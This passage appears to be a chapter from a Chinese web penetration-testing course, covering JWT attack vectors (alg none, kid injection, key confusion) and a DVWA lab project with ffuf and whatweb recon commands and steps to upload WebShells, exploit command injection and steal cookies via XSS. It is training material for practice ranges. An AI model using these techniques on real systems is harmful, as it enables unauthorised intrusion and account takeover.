**JWT 结构：**

JWT（JSON Web Token）由三部分组成：`Header.Payload.Signature`

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c
```

**JWT 攻击向量：**

| 攻击方式 | 说明 |
|----------|------|
| 签名算法修改（alg: none） | 将算法改为 none，移除签名验证 |
| 密钥混淆（kid） | 修改 kid 参数，可能导致 SQL 注入/路径遍历 |
| 签名密钥泄露 | 爆破弱密钥 |
| 使用 HS256 时使用公钥 | 将算法改为 HS256，使用 RSA 公钥作为密钥 |

### 本节练习

**练习 3.5.1：SSRF 靶场实战**

使用 OWASP WebGoat 或其他靶场练习 SSRF 攻击，尝试访问内网资源。

**练习 3.5.2：JWT 攻击实战**

使用 JWT.io 分析和修改 JWT Token，尝试将算法改为 `none` 或使用弱密钥签名。

### 延伸阅读

1. **PortSwigger SSRF** - SSRF 详细教程
2. **PortSwigger XXE** - XXE 详细教程
3. **JWT.io**（https://jwt.io/）- JWT 在线分析工具

---

## 3.6 项目实战：对靶场系统进行完整的 Web 漏洞挖掘

### 项目目标

对 DVWA 靶场（Low、Medium、High 三个难度）进行完整的 Web 漏洞挖掘，记录所有发现的漏洞，并输出漏洞报告。

### 项目要求

**漏洞覆盖要求：**

- SQL 注入（至少 2 种类型）
- XSS（三种类型都要尝试）
- CSRF
- 文件上传
- 命令注入
- SSRF 或 XXE（如靶场支持）

**输出要求：**

每个漏洞需要包含：
1. 漏洞名称和位置
2. 漏洞原理分析
3. 漏洞验证步骤（PoC）
4. 漏洞危害评估
5. 修复建议

### 详细步骤

**第一步：信息收集**

```bash
# 1. 目录扫描
ffuf -w /usr/share/wordlists/dirb/common.txt -u http://192.168.1.101/DVWA/FUZZ -mc 200,403

# 2. 指纹识别
whatweb -a 3 http://192.168.1.101/DVWA/
```

**第二步：漏洞测试**

按模块逐一测试：

```
1. SQL Injection：手动注入 + Sqlmap 自动化
2. XSS：反射型、存储型、DOM 型
3. CSRF：Burp Suite 生成 POC
4. File Upload：上传 WebShell + 连接
5. Command Injection：写入 WebShell
6. CSRF：分析 Token 验证
```

**第三步：撰写报告**

使用以下模板：

```markdown
# 漏洞报告

## 漏洞 1：SQL 注入
- **位置**：/DVWA/vulnerabilities/sqli/
- **级别**：高危
- **CVSS**：9.8
- **原理**：...
- **PoC**：...
- **修复建议**：使用参数化查询
```

---

## 本章检查清单

### 知识点

- [ ] 理解 SQL 注入的本质是"用户输入被解析为 SQL 代码"
- [ ] 掌握 UNION、Boolean、Time-based 三种 SQL 注入方法
- [ ] 理解 XSS 的三种类型及其区别
- [ ] 理解 CSRF 攻击的原理
- [ ] 理解文件上传漏洞的原理和 WebShell 概念
- [ ] 理解命令注入的原理和连接符用法
- [ ] 了解 SSRF、XXE、JWT 安全的原理

### 技能

- [ ] 能够使用手动注入发现 SQL 注入
- [ ] 能够使用 Sqlmap 进行自动化 SQL 注入测试
- [ ] 能够利用 XSS 漏洞窃取 Cookie
- [ ] 能够使用 BeEF 框架进行浏览器攻击
- [ ] 能够上传 WebShell 并连接
- [ ] 能够利用命令注入写入 WebShell

### 能独立完成

- [ ] 对 DVWA 靶场完成完整的漏洞挖掘
- [ ] 撰写专业的渗透测试漏洞报告
- [ ] 针对每个漏洞提供修复建议
